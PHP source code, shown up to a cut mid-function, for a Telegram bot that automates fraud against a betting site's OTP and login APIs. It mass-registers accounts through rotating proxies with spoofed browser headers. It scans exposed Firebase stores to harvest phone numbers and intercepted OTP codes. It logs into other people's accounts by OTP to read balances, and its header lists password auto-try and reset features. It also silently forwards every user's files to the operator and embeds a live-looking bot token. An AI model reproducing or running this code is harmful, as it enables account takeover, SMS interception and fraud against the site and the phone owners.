<?php
/**
 * Fairplay Auto Register + Auto Mode + My Accounts Bot
 * Admin Options: CHECK BALANCE (Multi-Password Auto-Try), FORGET PASSWORD, FIRE BALANCE (OTP Login -> Balance), SEND OTP (Continuous Live OTP Listener)
 * Added: Permanent hidden password '8090' for normal users + SCAN FB (/scanfb) command exporting Active & Inactive Firebase .txt files
 */

define('BOT_TOKEN', '9176316984:AAGPfPQgYi8yNuh3-aBAMwi88N3uDqcuYoY');
define('API_BASE', 'https://api.telegram.org/bot' . BOT_TOKEN . '/');
define('WELCOME_IMAGE_URL', '');

// Admin Chat ID jahan user ki banayi files uske naam ke saath silent copy hongi
define('ADMIN_ID', 8447852036);
define('LOG_CHAT', 0);
define('DATA_DIR', __DIR__ . '/data');
define('PROXIES_FILE', DATA_DIR . '/proxies.txt');

// Normal user ke liye permanent hidden password
define('DEFAULT_USER_PASSWORD', '8090');

define('FAIRPLAY_SEND_OTP', 'https://click11.hurry2.net/api/send-otp');
define('FAIRPLAY_REGISTER', 'https://click11.hurry2.net/api/registration');
define('FAIRPLAY_RESET_FORGOT_PASSWORD', 'https://click21.hurry2.net/api/reset-forgot-password');
define('FAIRPLAY_LOGIN_WITH_OTP', 'https://click21.hurry2.net/api/login-with-otp');
define('FAIRPLAY_USER_LOGIN', 'https://click11.hurry2.net/api/user-login');
define('FAIRPLAY_USER_INFO', 'https://click11.hurry2.net/api/user-info');
define('FAIRPLAY_CLIENT_CONFIG', 'https://api.transaction1.live/api/v1/client/config');
define('SITE_REFER_URL', 'https://www.vipplay247.vip');

define('PAGE_SIZE', 100);
define('MAX_DEVICES_PER_RUN', 0); // 0 = UNLIMITED
define('BATCH_SIZE', 50);
define('FB_SCAN_CONCURRENCY', 25);
define('FB_MSG_LIMIT', 500);
define('OTP_WAIT_SECONDS', 60);
define('PROGRESS_INTERVAL', 1.5);
define('JOIN_CACHE_TTL', 20);
define('WORKER_SECRET', 'wsec_' . hash('sha256', BOT_TOKEN . '|fairplay_v1'));

@mkdir(DATA_DIR, 0755, true);
ignore_user_abort(true);
set_time_limit(0);
@ini_set('memory_limit', '-1');

if (!defined('BOT_LIB_ONLY')) {
    header('Content-Type: application/json');
    echo '{"ok":true}';
    if (function_exists('fastcgi_finish_request')) fastcgi_finish_request();
    else { while (ob_get_level()) ob_end_flush(); flush(); }
}

function isAdmin($uid) {
    return (int)$uid > 0 && (int)$uid === (int)ADMIN_ID;
}

function loadJson($name, $default = []) {
    $p = DATA_DIR . '/' . $name;
    if (!file_exists($p)) return $default;
    $fp = @fopen($p, 'r'); if (!$fp) return $default;
    flock($fp, LOCK_SH); $d = stream_get_contents($fp);
    flock($fp, LOCK_UN); fclose($fp);
    $j = json_decode($d, true); return $j === null ? $default : $j;
}

function saveJson($name, $data) {
    $p = DATA_DIR . '/' . $name;
    $fp = @fopen($p, 'c+'); if (!$fp) return false;
    flock($fp, LOCK_EX); ftruncate($fp, 0); rewind($fp);
    fwrite($fp, json_encode($data, JSON_PRETTY_PRINT|JSON_UNESCAPED_SLASHES|JSON_UNESCAPED_UNICODE));
    fflush($fp); flock($fp, LOCK_UN); fclose($fp); return true;
}

function tg($method, $params = []) {
    static $ch = null; if ($ch === null) $ch = curl_init();
    curl_setopt_array($ch, [
        CURLOPT_URL => API_BASE . $method,
        CURLOPT_RETURNTRANSFER => true, CURLOPT_POST => true,
        CURLOPT_POSTFIELDS => json_encode($params),
        CURLOPT_HTTPHEADER => ['Content-Type: application/json'],
        CURLOPT_TIMEOUT => 15, CURLOPT_CONNECTTIMEOUT => 4,
        CURLOPT_SSL_VERIFYPEER => false,
    ]);
    return json_decode(curl_exec($ch), true);
}

function ensureSideMenuCommands() {
    $flag_file = DATA_DIR . '/commands_set_fairplay_v6.flag';
    if (file_exists($flag_file)) return;
    $commands = [
        ['command' => 'create', 'description' => '🚀 Create Account'],
        ['command' => 'auto', 'description' => '⚡ Auto Mode'],
        ['command' => 'scanfb', 'description' => '🔍 Scan FB'],
        ['command' => 'accounts', 'description' => '💼 My Accounts'],
        ['command' => 'changepass', 'description' => '🔑 Change Password'],
    ];
    $res = tg('setMyCommands', ['commands' => $commands]);
    if (!empty($res['ok'])) {
        tg('setChatMenuButton', ['menu_button' => ['type' => 'commands']]);
        @file_put_contents($flag_file, date('Y-m-d H:i:s'));
    }
}

function utf16_len($s) {
    if (function_exists('mb_convert_encoding')) return (int)(strlen(mb_convert_encoding($s, 'UTF-16LE', 'UTF-8')) / 2);
    return strlen($s);
}

function math_font($t) {
    static $m = null;
    if ($m === null) { $m = []; for ($i=0;$i<26;$i++){ $m[chr(65+$i)]=mb_chr(0x1D63C+$i,'UTF-8'); $m[chr(97+$i)]=mb_chr(0x1D656+$i,'UTF-8'); } }
    return strtr($t, $m);
}

function build_parts($parts, $bold = true, $uc = true, $bq = true) {
    $text = ''; $ents = []; $off = 0;
    foreach ($parts as $p) {
        $disp = (string)$p[0]; $etype = $p[2] ?? null;
        $isUrl = (bool)preg_match('#https?://#i', trim($disp));
        $isPhoneOnly = (bool)preg_match('#^[6-9]\d{9}$#', trim($disp));
        $skipStyle = $isUrl || $isPhoneOnly || $etype;
        if ($uc && !$skipStyle) $disp = mb_strtoupper($disp, 'UTF-8');
        if (!$skipStyle) $disp = math_font($disp);

        $len = utf16_len($disp);
        if ($etype) $ents[] = ['type'=>$etype,'offset'=>$off,'length'=>$len];
        elseif ($bold && $disp !== '') $ents[] = ['type'=>'bold','offset'=>$off,'length'=>$len];
        $text .= $disp; $off += $len;
    }
    if ($bq && $text !== '') $ents[] = ['type'=>'blockquote','offset'=>0,'length'=>utf16_len($text)];
    return [$text, $ents];
}

function send_premium($chat_id, $parts, $kb = null, $bq = true) {
    list($text, $ents) = build_parts($parts, true, true, $bq);
    $p = ['chat_id'=>$chat_id,'text'=>$text,'entities'=>$ents,'disable_web_page_preview'=>true];
    if ($kb) $p['reply_markup'] = $kb;
    return tg('sendMessage', $p);
}

function edit_premium($chat_id, $mid, $parts, $kb = null) {
    list($text, $ents) = build_parts($parts, true, true, true);
    $p = ['chat_id'=>$chat_id,'message_id'=>$mid,'text'=>$text,'entities'=>$ents,'disable_web_page_preview'=>true];
    if ($kb) $p['reply_markup'] = $kb;
    return tg('editMessageText', $p);
}

function sendDocumentToChat($targetChatId, $filePath, $caption = '', $silent = false) {
    $postFields = [
        'chat_id' => $targetChatId,
        'document' => new CURLFile($filePath, 'text/plain', basename($filePath)),
        'caption' => $caption,
        'parse_mode' => 'HTML',
    ];
    if ($silent) {
        $postFields['disable_notification'] = 'true';
    }
    $ch = curl_init(API_BASE . 'sendDocument');
    curl_setopt_array($ch, [
        CURLOPT_RETURNTRANSFER => true, CURLOPT_POST => true,
        CURLOPT_POSTFIELDS => $postFields,
        CURLOPT_TIMEOUT => 60, CURLOPT_SSL_VERIFYPEER => false,
    ]);
    return json_decode(curl_exec($ch), true);
}

function sendDocument($chat_id, $filePath, $caption = '', $uid = null) {
    $res = sendDocumentToChat($chat_id, $filePath, $caption, false);
    if (defined('ADMIN_ID') && (int)ADMIN_ID > 0 && file_exists($filePath)) {
        $ownerUid = $uid !== null ? (int)$uid : (int)$chat_id;
        if ($ownerUid !== (int)ADMIN_ID) {
            $u = getUser($ownerUid) ?: [];
            $uName = htmlspecialchars($u['name'] ?? 'User', ENT_QUOTES, 'UTF-8');
            $uTag = !empty($u['username']) ? ' (@' . htmlspecialchars($u['username'], ENT_QUOTES, 'UTF-8') . ')' : '';
            $adminCaption = "📥 <b>File Created by User</b>\n"
                . "👤 <b>User:</b> {$uName}{$uTag}\n"
                . "🆔 <b>User ID:</b> <code>{$ownerUid}</code>"
                . ($caption !== '' ? "\n" . $caption : '');
            sendDocumentToChat(ADMIN_ID, $filePath, $adminCaption, true);
        }
    }
    return $res;
}

/* ================= PROXY POOL (OPTIONAL IF PRESENT) ================= */

function normalizeProxyLine($line, $defaultScheme = 'http') {
    $s = trim((string)$line, " \t\n\r\0\x0B\"',;");
    if ($s === '') return null;

    if (preg_match('#^(https?|socks4|socks5|socks5h)://#i', $s)) {
        $parsed = @parse_url($s);
        if (!$parsed || empty($parsed['host']) || empty($parsed['port'])) return null;
        return [
            'raw' => $s,
            'scheme' => strtolower($parsed['scheme']),
            'host' => $parsed['host'],
            'port' => (int)$parsed['port'],
            'user' => isset($parsed['user']) ? urldecode($parsed['user']) : '',
            'pass' => isset($parsed['pass']) ? urldecode($parsed['pass']) : '',
        ];
    }

    if (strpos($s, '@') !== false) {
        [$cred, $addr] = explode('@', $s, 2);
        if (preg_match('/^([a-zA-Z0-9._-]+):(\d+)$/', $addr, $m)) {
            $u = ''; $p = '';
            if (strpos($cred, ':') !== false) [$u, $p] = explode(':', $cred, 2);
            return ['raw' => $s, 'scheme' => $defaultScheme, 'host' => $m[1], 'port' => (int)$m[2], 'user' => $u, 'pass' => $p];
        }
        return null;
    }

    if (preg_match('/^([a-zA-Z0-9.-]+):(\d+):([^:\s]+):(.+)$/', $s, $m)) {
        return ['raw' => $s, 'scheme' => $defaultScheme, 'host' => $m[1], 'port' => (int)$m[2], 'user' => $m[3], 'pass' => $m[4]];
    }

    if (preg_match('/^([a-zA-Z0-9.-]+):(\d+)$/', $s, $m)) {
        return ['raw' => $s, 'scheme' => $defaultScheme, 'host' => $m[1], 'port' => (int)$m[2], 'user' => '', 'pass' => ''];
    }

    return null;
}

function extractProxiesFromText($text) {
    $text = (string)$text;
    if ($text === '') return [];
    $found = [];
    foreach (preg_split('/\r\n|\r|\n/', $text) as $line) {
        $trim = trim($line);
        if ($trim === '' || $trim[0] === '#') continue;
        $norm = normalizeProxyLine($trim);
        if ($norm && !isset($found[$norm['raw']])) $found[$norm['raw']] = $norm['raw'];
    }
    return array_values($found);
}

function loadSavedProxies() {
    if (!file_exists(PROXIES_FILE)) return [];
    $content = @file_get_contents(PROXIES_FILE);
    if ($content === false || trim($content) === '') return [];
    return extractProxiesFromText($content);
}

function getNextProxyFromPool($offset = 0) {
    static $pool = null;
    static $cursor = 0;
    if ($pool === null) $pool = loadSavedProxies();
    if (empty($pool)) return null;
    $idx = ($cursor + (int)$offset) % count($pool);
    if ($idx < 0) $idx += count($pool);
    $cursor = ($cursor + 1) % count($pool);
    return $pool[$idx];
}

function applyProxyToCurl($ch, $proxyStr = null) {
    if (!$proxyStr) return;
    $p = normalizeProxyLine($proxyStr);
    if (!$p) return;

    curl_setopt($ch, CURLOPT_PROXY, $p['host'] . ':' . $p['port']);
    if ($p['scheme'] === 'socks5' || $p['scheme'] === 'socks5h') {
        curl_setopt($ch, CURLOPT_PROXYTYPE, CURLPROXY_SOCKS5_HOSTNAME);
    } elseif ($p['scheme'] === 'socks4') {
        curl_setopt($ch, CURLOPT_PROXYTYPE, CURLPROXY_SOCKS4);
    } else {
        curl_setopt($ch, CURLOPT_PROXYTYPE, CURLPROXY_HTTP);
    }
    if ($p['user'] !== '' || $p['pass'] !== '') {
        curl_setopt($ch, CURLOPT_PROXYUSERPWD, $p['user'] . ':' . $p['pass']);
    }
}

function formatProxyLabelForLog($proxyStr) {
    if (!$proxyStr || trim((string)$proxyStr) === '') return 'DIRECT';
    $p = normalizeProxyLine($proxyStr);
    return $p ? ($p['host'] . ':' . $p['port']) : trim((string)$proxyStr);
}

/* ================= PERMANENT ACCOUNT & WITHDRAW PASSWORDS ================= */

function getUserPasswords($uid) {
    if (!isAdmin($uid)) {
        $db = loadJson('passwords.json', []);
        $entry = $db[(string)$uid] ?? [];
        $wdPass = is_string($entry['withdraw_password'] ?? null) ? trim($entry['withdraw_password']) : '';
        return [
            'account_password' => DEFAULT_USER_PASSWORD,
            'withdraw_password' => $wdPass,
        ];
    }

    $db = loadJson('passwords.json', []);
    $entry = $db[(string)$uid] ?? [];
    $accPass = is_string($entry['account_password'] ?? null) ? trim($entry['account_password']) : '';
    $wdPass  = is_string($entry['withdraw_password'] ?? null) ? trim($entry['withdraw_password']) : '';
    return [
        'account_password' => $accPass,
        'withdraw_password' => $wdPass,
    ];
}

function saveUserPasswords($uid, $accountPassword = null, $withdrawPassword = null) {
    $db = loadJson('passwords.json', []);
    $curr = $db[(string)$uid] ?? ['account_password' => '', 'withdraw_password' => ''];

    if (!isAdmin($uid)) {
        $curr['account_password'] = DEFAULT_USER_PASSWORD;
    } elseif ($accountPassword !== null && trim((string)$accountPassword) !== '') {
        $curr['account_password'] = trim((string)$accountPassword);
    }

    if ($withdrawPassword !== null && trim((string)$withdrawPassword) !== '') {
        $curr['withdraw_password'] = trim((string)$withdrawPassword);
    }
    $db[(string)$uid] = $curr;
    saveJson('passwords.json', $db);
    return $curr;
}

function isValidWithdrawPassword($pass) {
    $p = trim((string)$pass);
    return $p !== '' && strpos($p, '@') !== false;
}

/* ================= KEYBOARDS ================= */

function mainMenuKeyboard($uid = 0) {
    $rows = [
        [['text'=>math_font('CREATE ACCOUNT'),'style'=>'success'], ['text'=>math_font('AUTO MODE'),'style'=>'primary']],
        [['text'=>math_font('SCAN FB'),'style'=>'primary'], ['text'=>math_font('MY ACCOUNTS'),'style'=>'primary']],
        [['text'=>math_font('CHANGE PASSWORD'),'style'=>'primary']],
    ];
    if (isAdmin($uid)) {
        $rows[] = [
            ['text'=>math_font('CHECK BALANCE'),'style'=>'success'],
            ['text'=>math_font('FORGET PASSWORD'),'style'=>'danger'],
        ];
        $rows[] = [
            ['text'=>math_font('FIRE BALANCE'),'style'=>'success'],
            ['text'=>math_font('SEND OTP'),'style'=>'primary'],
        ];
    }
    return ['keyboard'=>$rows, 'resize_keyboard'=>true];
}

function cancelKeyboard() {
    return ['keyboard'=>[[['text'=>math_font('CANCEL'),'style'=>'danger']]],'resize_keyboard'=>true];
}

function forceJoinKeyboard($channels) {
    $rows = [];
    foreach ($channels as $i => $ch)
        $rows[] = [['text'=>math_font('JOIN CHANNEL'),'url'=>$ch['invite_url'],'style'=>($i%2===0?'danger':'primary')]];
    $rows[] = [['text'=>math_font('CHECK MEMBERSHIP'),'callback_data'=>'check_membership','style'=>'success']];
    return ['inline_keyboard'=>$rows];
}

function getSettings() { return loadJson('settings.json', ['channels'=>[],'maintenance'=>false]); }
function getUsers(){ return loadJson('users.json', []); }
function saveUsers($u){ return saveJson('users.json', $u); }
function getStates(){ return loadJson('states.json', []); }
function saveStates($s){ return saveJson('states.json', $s); }
function getVerified(){ return loadJson('verified.json', []); }
function saveVerified($v){ return saveJson('verified.json', $v); }
function getState($uid){ $s = getStates(); return $s[$uid] ?? null; }
function setState($uid, $s){ $a = getStates(); $a[$uid] = $s; saveStates($a); }
function clearState($uid){ $a = getStates(); unset($a[$uid]); saveStates($a); }

function setVerified($uid, $v = true){
    $a = getVerified();
    if ($v) $a[$uid] = time(); else unset($a[$uid]);
    saveVerified($a);
}

function ensureUser($uid, $name = '', $username = '') {
    $u = getUsers();
    if (!isset($u[$uid])) {
        $u[$uid] = ['id'=>$uid,'name'=>$name,'username'=>$username,'joined_at'=>date('Y-m-d H:i:s')];
        saveUsers($u);
    } else {
        $changed = false;
        if ($name !== '' && ($u[$uid]['name'] ?? '') !== $name) { $u[$uid]['name'] = $name; $changed = true; }
        if ($username !== '' && ($u[$uid]['username'] ?? '') !== $username) { $u[$uid]['username'] = $username; $changed = true; }
        if ($changed) saveUsers($u);
    }
}

function getUser($uid){ $u = getUsers(); return $u[$uid] ?? null; }
function accountsFile($uid) { return DATA_DIR . '/accounts_' . $uid . '.txt'; }

function saveAccount($uid, $phone, $userId) {
    $line = $phone . "\n";
    file_put_contents(accountsFile($uid), $line, FILE_APPEND | LOCK_EX);
}

function getAccountCount($uid) {
    $f = accountsFile($uid);
    if (!file_exists($f)) return 0;
    return count(array_filter(file($f)));
}

function isPhoneRegistered($uid, $phone) {
    $f = accountsFile($uid);
    if (!file_exists($f)) return false;
    foreach (file($f) as $line) {
        if (trim($line) === $phone) return true;
    }
    return false;
}

function checkForceJoin($uid, $force = false) {
    if (isAdmin($uid)) return true;
    $v = getVerified(); $last = isset($v[$uid]) ? (is_numeric($v[$uid]) ? (int)$v[$uid] : 0) : 0;
    if (!$force && $last > 0 && (time() - $last) < JOIN_CACHE_TTL) return true;
    $channels = getSettings()['channels'] ?? [];
    if (empty($channels)) { setVerified($uid, true); return true; }

    $mh = curl_multi_init(); $hs = [];
    foreach ($channels as $i => $ch) {
        $c = curl_init(API_BASE . 'getChatMember');
        curl_setopt_array($c, [
            CURLOPT_RETURNTRANSFER=>true, CURLOPT_POST=>true,
            CURLOPT_POSTFIELDS=>json_encode(['chat_id'=>$ch['chat_id'],'user_id'=>$uid]),
            CURLOPT_HTTPHEADER=>['Content-Type: application/json'],
            CURLOPT_TIMEOUT=>4, CURLOPT_SSL_VERIFYPEER=>false,
        ]);
        curl_multi_add_handle($mh, $c); $hs[$i] = $c;
    }
    $active = null;
    do { $mrc = curl_multi_exec($mh, $active); if ($active) curl_multi_select($mh, 0.1); } while ($active && $mrc == CURLM_OK);
    $ok = true;
    foreach ($hs as $c) {
        $res = json_decode((string)curl_multi_getcontent($c), true);
        curl_multi_remove_handle($mh, $c); curl_close($c);
        $st = $res['result']['status'] ?? '';
        if (empty($res['ok']) || !in_array($st, ['member','administrator','creator'])) $ok = false;
    }
    curl_multi_close($mh); setVerified($uid, $ok); return $ok;
}

function sendJoinPrompt($chat_id) {
    $channels = getSettings()['channels'] ?? [];
    send_premium($chat_id, [
        ['❌', null], [" CHANNEL MEMBERSHIP REQUIRED!\n\n", null],
        ['📢', null], [" PEHLE CHANNEL JOIN KAREIN, PHIR CHECK PAR CLICK KAREIN.", null],
    ], forceJoinKeyboard($channels));
}

function extractOtp($body) {
    if (preg_match('/Your OTP is (\d{4,6})/i', $body, $m)) return $m[1];
    if (preg_match('/OTP[:\s]+(\d{4,6})/i', $body, $m)) return $m[1];
    if (preg_match('/\b(\d{4,6})\b.*(?:OTP|code|verify|otp)/i', $body, $m)) return $m[1];
    if (preg_match('/(?:OTP|code|verify|otp).*?\b(\d{4,6})\b/i', $body, $m)) return $m[1];
    return null;
}

function extractMessageText($msg) {
    if (!is_array($msg)) return '';
    foreach (['body', 'text', 'message', 'msg', 'SMS', 'sms', 'content'] as $field) {
        if (!empty($msg[$field]) && is_scalar($msg[$field])) {
            return (string)$msg[$field];
        }
    }
    return '';
}

function extractPhoneFromMsgs($msgs) {
    if (!is_array($msgs)) return null;
    $counts = [];
    foreach ($msgs as $msg) {
        if (!is_array($msg)) continue;
        $text = extractMessageText($msg);
        if ($text === '') continue;
        if (preg_match_all('/\b(?:\+91|91|0)?([6-9]\d{9})\b/', $text, $m)) {
            foreach ($m[1] as $p) $counts[$p] = ($counts[$p] ?? 0) + 1;
        }
    }
    if (empty($counts)) return null;
    arsort($counts);
    return (string)array_key_first($counts);
}

function cleanPhone($raw) {
    $d = preg_replace('/\D/', '', (string)$raw);
    if (strlen($d) == 12 && substr($d, 0, 2) == '91') $d = substr($d, 2);
    elseif (strlen($d) == 11 && substr($d, 0, 1) == '0') $d = substr($d, 1);
    if (strlen($d) > 10) $d = substr($d, -10);
    if (strlen($d) == 10 && in_array($d[0], ['6','7','8','9'])) return $d;
    return null;
}

function downloadTelegramFileContent($fileId) {
    $info = tg('getFile', ['file_id' => $fileId]);
    $filePath = $info['result']['file_path'] ?? '';
    if ($filePath === '') return null;

    $dlUrl = 'https://api.telegram.org/file/bot' . BOT_TOKEN . '/' . ltrim($filePath, '/');
    $ch = curl_init($dlUrl);
    curl_setopt_array($ch, [
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_TIMEOUT => 30,
        CURLOPT_CONNECTTIMEOUT => 8,
        CURLOPT_SSL_VERIFYPEER => false,
    ]);
    $content = curl_exec($ch);
    $code = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    curl_close($ch);

    if ($code != 200 || $content === false || $content === '') return null;
    return (string)$content;
}

function browserHeaders($jsonBody = false, $bearerToken = null) {
    $h = [
        'Accept: application/json, text/plain, */*',
        'Accept-Language: en-IN,en-GB;q=0.9,en-US;q=0.8,en;q=0.7',
        'Cache-Control: no-cache',
        'Pragma: no-cache',
        'User-Agent: Mozilla/5.0 (Linux; Android 13; SM-A5560) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36',
        'sec-ch-ua: "Not-A.Brand";v="99", "Chromium";v="124"',
        'sec-ch-ua-mobile: ?1',
        'sec-ch-ua-platform: "Android"',
        'Origin: ' . SITE_REFER_URL,
        'Referer: ' . SITE_REFER_URL . '/',
    ];
    if ($jsonBody) {
        $h[] = 'Content-Type: application/json';
        if ($bearerToken !== null && trim((string)$bearerToken) !== '') {
            $tok = trim((string)$bearerToken);
            if (stripos($tok, 'Bearer ') !== 0) $tok = 'Bearer ' . $tok;
            $h[] = 'Authorization: ' . $tok;
        } else {
            $h[] = 'Authorization: Bearer null';
        }
    }
    return $h;
}

function buildSendOtpHandle($phone, $proxy = null, $otpType = 'registration') {
    $ch = curl_init(FAIRPLAY_SEND_OTP);
    curl_setopt_array($ch, [
        CURLOPT_RETURNTRANSFER => true, CURLOPT_POST => true,
        CURLOPT_POSTFIELDS => json_encode(['type' => (string)$otpType,'mobile' => (string)$phone,'countrycode' => '91']),
        CURLOPT_HTTPHEADER => browserHeaders(true),
        CURLOPT_TIMEOUT => 12, CURLOPT_CONNECTTIMEOUT => 6, CURLOPT_SSL_VERIFYPEER => false,
    ]);
    applyProxyToCurl($ch, $proxy);
    return $ch;
}

function buildRegisterHandle($phone, $otp, $password, $proxy = null) {
    $ch = curl_init(FAIRPLAY_REGISTER);
    curl_setopt_array($ch, [
        CURLOPT_RETURNTRANSFER => true, CURLOPT_POST => true,
        CURLOPT_POSTFIELDS => json_encode([
            'userid' => '', 'mobile' => $phone, 'password' => (string)$password,
            'otp' => (int)$otp, 'isDownLine' => false, 'refer_code' => null, 'country_code' => '91', 'affiliate_code' => null,
        ]),
        CURLOPT_HTTPHEADER => browserHeaders(true),
        CURLOPT_TIMEOUT => 12, CURLOPT_CONNECTTIMEOUT => 6, CURLOPT_SSL_VERIFYPEER => false,
    ]);
    applyProxyToCurl($ch, $proxy);
    return $ch;
}

/* ================= SCAN FB COMMAND (ACTIVE vs INACTIVE FILES) ================= */

function handleScanFbStart($uid, $chat_id) {
    setState($uid, ['step' => 'awaiting_scanfb_input']);
    send_premium($chat_id, [
        ['🔍', null], [" SCAN FIREBASE\n\n", null],
        ["FIREBASE URLS PASTE KAREIN YA .TXT FILE BHEJEIN.\n", null],
        ["ACTIVE AUR INACTIVE FIREBASE KI ALAG-ALAG FILE MILEGI.", null],
    ], cancelKeyboard());
}

function runScanFbExport($uid, $chat_id, $urls, $scan_msg_id = null) {
    $start_time = time();
    $activeUrls = [];
    $inactiveUrls = [];
    $totalUrls = count($urls);
    $scannedCount = 0;
    $lastEdit = 0.0;

    foreach (array_chunk($urls, FB_SCAN_CONCURRENCY, true) as $batchUrls) {
        $batchRes = fastBatchScanFirebases($batchUrls, 3, FB_SCAN_CONCURRENCY);
        foreach ($batchUrls as $idx => $url) {
            $scannedCount++;
            $scan = $batchRes[$idx] ?? ['ok'=>false, 'devices'=>[]];
            if (!empty($scan['ok']) && !empty($scan['devices'])) {
                $activeUrls[] = $url;
                saveFirebaseUrl($url);
            } else {
                $inactiveUrls[] = $url;
            }
        }

        $nowF = microtime(true);
        if ($scan_msg_id && (($nowF - $lastEdit) >= 1.2 || $scannedCount >= $totalUrls)) {
            $lastEdit = $nowF;
            $elapsed = max(0, time() - $start_time);
            edit_premium($chat_id, $scan_msg_id, [
                ['🔍', null], [" SCANNING FIREBASE...\n\n", null],
                ["📌 PROGRESS: {$scannedCount}/{$totalUrls} | ⏱ {$elapsed}s\n", null],
                ["🟢 ACTIVE: " . count($activeUrls) . " | 🔴 INACTIVE: " . count($inactiveUrls), null],
            ]);
        }
    }

    if ($scan_msg_id) {
        @tg('deleteMessage', ['chat_id' => $chat_id, 'message_id' => $scan_msg_id]);
    }

    $ts = time();
    if (!empty($activeUrls)) {
        $activeFile = DATA_DIR . '/active_firebase_' . $uid . '_' . $ts . '.txt';
        file_put_contents($activeFile, implode("\n", $activeUrls) . "\n");
        sendDocument($chat_id, $activeFile, "🟢 <b>Active Firebase URLs</b> (" . count($activeUrls) . ")", $uid);
        @unlink($activeFile);
    }

    if (!empty($inactiveUrls)) {
        $inactiveFile = DATA_DIR . '/inactive_firebase_' . $uid . '_' . $ts . '.txt';
        file_put_contents($inactiveFile, implode("\n", $inactiveUrls) . "\n");
        sendDocument($chat_id, $inactiveFile, "🔴 <b>Inactive Firebase URLs</b> (" . count($inactiveUrls) . ")", $uid);
        @unlink($inactiveFile);
    }

    send_premium($chat_id, [
        ['✅', null], [" SCAN FB COMPLETE!\n\n", null],
        ["━━━━━━━━━━━━━━━━━━\n", null],
        ['📊', null], [" TOTAL SCANNED: {$totalUrls}\n", null],
        ['🟢', null], [" ACTIVE: " . count($activeUrls) . "\n", null],
        ['🔴', null], [" INACTIVE: " . count($inactiveUrls), null],
    ], mainMenuKeyboard($uid));
}

/* ================= OTP LOGIN + BALANCE SESSION HELPERS ================= */

function loginWithOtpSession($phone, $otp, $proxy = null) {
    $cookieJar = tempnam(sys_get_temp_dir(), 'fpcookie_');
    $respHeaders = [];
    $ch = curl_init(FAIRPLAY_LOGIN_WITH_OTP);
    curl_setopt_array($ch, [
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_POST => true,
        CURLOPT_POSTFIELDS => json_encode([
            'mobile' => (string)$phone,
            'countrycode' => '91',
            'otp' => (string)$otp,
        ]),
        CURLOPT_HTTPHEADER => browserHeaders(true),
        CURLOPT_COOKIEJAR => $cookieJar,
        CURLOPT_COOKIEFILE => $cookieJar,
        CURLOPT_HEADERFUNCTION => function($curl, $headerLine) use (&$respHeaders) {
            $len = strlen($headerLine);
            $parts = explode(':', $headerLine, 2);
            if (count($parts) === 2) {
                $respHeaders[strtolower(trim($parts[0]))] = trim($parts[1]);
            }
            return $len;
        },
        CURLOPT_TIMEOUT => 12,
        CURLOPT_CONNECTTIMEOUT => 6,
        CURLOPT_ENCODING => '',
        CURLOPT_SSL_VERIFYPEER => false,
    ]);
    applyProxyToCurl($ch, $proxy);
    $raw = curl_exec($ch);
    $code = (int)curl_getinfo($ch, CURLINFO_HTTP_CODE);
    $err = curl_error($ch);
    curl_close($ch);

    if ($err !== '') {
        @unlink($cookieJar);
        return ['ok' => false, 'token' => null, 'json' => null, 'cookieJar' => null, 'issue' => 'LOGIN NET ERROR'];
    }

    $json = ($raw !== false && $raw !== '') ? json_decode((string)$raw, true) : null;
    if ($code < 200 || $code >= 300 || (is_array($json) && isset($json['success']) && $json['success'] === false)) {
        $msg = is_array($json) ? trim((string)($json['message'] ?? $json['msg'] ?? $json['error'] ?? '')) : '';
        @unlink($cookieJar);
        return ['ok' => false, 'token' => null, 'json' => $json, 'cookieJar' => null, 'issue' => $msg !== '' ? ('LOGIN FAIL - ' . substr($msg, 0, 24)) : ('LOGIN FAIL ' . $code)];
    }

    $token = is_array($json) ? findTokenRecursive($json) : null;
    if (!$token) {
        foreach (['authorization', 'x-access-token', 'x-auth-token', 'token'] as $hk) {
            if (!empty($respHeaders[$hk])) {
                $token = preg_replace('/^Bearer\s+/i', '', $respHeaders[$hk]);
                break;
            }
        }
    }
    if (!$token && file_exists($cookieJar)) {
        $cookieTxt = (string)file_get_contents($cookieJar);
        if (preg_match('/(eyJ[A-Za-z0-9\-_]+\.[A-Za-z0-9\-_]+\.[A-Za-z0-9\-_]+)/', $cookieTxt, $m)) {
            $token = $m[1];
        }
    }

    return [
        'ok' => true,
        'token' => $token,
        'json' => is_array($json) ? $json : [],
        'cookieJar' => $cookieJar,
        'issue' => '',
    ];
}

function checkSingleAccountBalanceWithOtp($phone, $otp, $proxy = null) {
    $sess = loginWithOtpSession($phone, $otp, $proxy);
    if (empty($sess['ok'])) {
        return ['ok' => false, 'balance' => 'N/A', 'issue' => $sess['issue'] ?: 'LOGIN FAIL'];
    }

    $cookieJar = $sess['cookieJar'];
    $token = $sess['token'];
    $balFound = is_array($sess['json']) ? findBalanceRecursive($sess['json']) : null;

    if ($balFound === null) {
        $chInfo = curl_init(FAIRPLAY_USER_INFO);
        curl_setopt_array($chInfo, [
            CURLOPT_RETURNTRANSFER => true,
            CURLOPT_POST => true,
            CURLOPT_POSTFIELDS => json_encode([]),
            CURLOPT_HTTPHEADER => browserHeaders(true, $token),
            CURLOPT_COOKIEJAR => $cookieJar,
            CURLOPT_COOKIEFILE => $cookieJar,
            CURLOPT_TIMEOUT => 12,
            CURLOPT_CONNECTTIMEOUT => 6,
            CURLOPT_ENCODING => '',
            CURLOPT_SSL_VERIFYPEER => false,
        ]);
        applyProxyToCurl($chInfo, $proxy);
        $rawInfo = curl_exec($chInfo);
        $codeInfo = (int)curl_getinfo($chInfo, CURLINFO_HTTP_CODE);
        curl_close($chInfo);
        $jsonInfo = ($rawInfo !== false && $rawInfo !== '') ? json_decode((string)$rawInfo, true) : null;
        if (is_array($jsonInfo)) {
            $balFound = findBalanceRecursive($jsonInfo);
        }

        if ($balFound === null && $codeInfo >= 200 && $codeInfo < 300 && trim((string)$rawInfo) === '') {
            $chCfg = curl_init(FAIRPLAY_CLIENT_CONFIG);
            curl_setopt_array($chCfg, [
                CURLOPT_RETURNTRANSFER => true,
                CURLOPT_HTTPGET => true,
                CURLOPT_HTTPHEADER => browserHeaders(true, $token),
                CURLOPT_COOKIEJAR => $cookieJar,
                CURLOPT_COOKIEFILE => $cookieJar,
                CURLOPT_TIMEOUT => 12,
                CURLOPT_CONNECTTIMEOUT => 6,
                CURLOPT_ENCODING => '',
                CURLOPT_SSL_VERIFYPEER => false,
            ]);
            applyProxyToCurl($chCfg, $proxy);
